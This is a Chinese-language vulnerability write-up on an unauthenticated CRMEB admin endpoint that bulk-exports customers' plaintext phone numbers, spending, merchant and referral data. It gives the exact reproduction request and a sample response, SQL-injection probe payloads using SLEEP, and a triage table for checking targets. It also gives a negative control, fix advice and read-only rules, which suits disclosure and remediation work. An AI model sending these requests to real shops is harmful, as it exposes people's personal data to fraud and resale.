# CRMEB /sys/profit_pool/equity_users —— 零鉴权批量导出权益用户 PII

> 同根因条目：`crmeb-sys-profit-pool-unauth-config-overview`（同路由组读配置 + 无鉴权 release/trigger）。
> 本条增量：用户侧批量导出点 `equity_users`，返回全量明文手机号与商户/资金数据，危害面是个人信息泄露而非配置泄露。
> 正文中的手机号、商户名、域名均按合规要求脱敏，复现时以目标实际回显为准。

## 1. 适用面与前置

- CRMEB（PHP）电商/分销系统，后台管理路由前缀 `/sys`（adminapi）。
- 站点在 `/sys/profit_pool` 下有二开「权益池 / 资金池 / 分销返佣」模块（特征字段 `release_rate`、`rebate_rate`、`round_targets`、`consume_value`、`spread_points`）。
- 前端入口常见 `/equity_pool/admin/equity_pool_overview.html`，该页 JS 自身就会请求这批接口。
- **无需账号、Cookie、Token、Authorization**。
- 建议 `--noproxy '*'` 直连，避免本地代理改变回包导致误判。

## 2. 复现请求与回显

```
GET /sys/profit_pool/equity_users?page=1&limit=1000 HTTP/2
Host: <target>
User-Agent: Mozilla/5.0
Accept: application/json
```

```
HTTP/2 200   (实测 25,990 字节)
{"status":200,"message":"success","data":{
  "count":65,
  "list":[{
    "uid":10008,
    "nickname":"155****4111",          // 昵称已打码
    "phone":"138********",             // ← phone 字段完整明文，未脱敏
    "avatar":"",
    "spread_points":"18238.98",
    "merchant_points":"40.32",
    "commission_points":"3.36",
    "account_frozen":0,
    "consume_value":18279.3,
    "consume_points":3.36,
    "coupon_total":3.36,
    "mer_id":39,
    "mer_name":"<MERCHANT_A>",         // 商户归属
    "frozen_total":0,
    "wallet_total":0,
    "order_count":5,
    "last_time":"2026-11-04 16:50:38",
    "rebate_amount":0,
    "inviter_uid":10007,               // 邀请上下线关系
    "inviter_nickname":"<REDACTED>"
  }, ... ]}}
```

- `limit` 实测可设到 1000，一次返回全部 65 条；`count` 与 `list` 长度一致时无需翻页。
- 单批实测统计：65 个 uid，63 个完整明文手机号，12 家商户；`consume_value` 合计 174,318.97，`spread_points` 合计 174,278.32。

## 3. 负控（必做）

```
GET /sys/order/lst?page=1&limit=2
→ HTTP/2 200  {"status":400,"message":"请登录"}
```

同 `/sys` 前缀的其它管理接口要求登录，说明：

- 不是全站无鉴权；
- 不是伪造的 success 包；
- 是 `/sys/profit_pool` 路由组独立漏挂鉴权。

注意 `/sys/user/lst` 返回 `{"status":400,"message":"接口不存在"}`，属路由命名不存在（二开模块用 `equity_users`），不能当作负控。

## 4. 注入面探测（阴性，可跳过）

```
GET /sys/profit_pool/equity_users?page=1&limit=1000&keyword=abc'            → 200，count=0，0.10s
GET /sys/profit_pool/equity_users?page=1&limit=1000&keyword=1' AND SLEEP(3)-- -  → 200，0.11s
GET /sys/profit_pool/equity_users?page=1&limit=1000&keyword=1) AND SLEEP(3)-- -  → 200，0.11s
```

无报错、无延时（基线 0.097s），判定查询构造器已参数化，不存在 SQL 注入，不能经此转命令执行/写文件。

## 5. 判据速记

| 现象 | 结论 |
|---|---|
| 200 + `{"status":200,"message":"success","data":{"count":N,"list":[...]}}`，list 含明文 phone | 未授权批量导出成立 |
| 200 + `{"status":400,"message":"请登录"}` | 鉴权正常（版本/二开方式不同） |
| 404 | 该部署无此路由，换目标 |
| 200 但 count=0 / list 空 | 接口通但无业务数据，仍属非预期，情报价值低 |
| 403 / 302 跳登录页 | 有前置网关或已改版，重核前缀 |

## 6. 影响

零成本批量获取生产环境高价值客户的实名手机号 + 消费能力 + 所属商户 + 邀请关系链，可用于精准诈骗、凭据复用验证登录、商户营销数据倒卖，属《个人信息保护法》意义下的敏感个人信息批量泄露。

## 7. 修复建议

1. `/sys/profit_pool` 路由组统一挂 CRMEB 管理员鉴权中间件，与 `/sys/order`、`/sys/system` 对齐；
2. `equity_users` 返回的手机号一律脱敏，导出类需求走带审计的独立接口；
3. `limit` 设上限（如 ≤100）并加频率限制；
4. 排查同组其余路由（`release/trigger`、`daily_toggle`、`user/freeze` 等）的同类鉴权遗漏。

## 8. 操作纪律

- 全程只读。禁止调用同组写接口：`release/trigger` 可能真实触发资金池释放，`user/freeze`、`daily_toggle` 会改业务状态。
- 原始响应落盘前先对手机号、姓名、商户名做脱敏。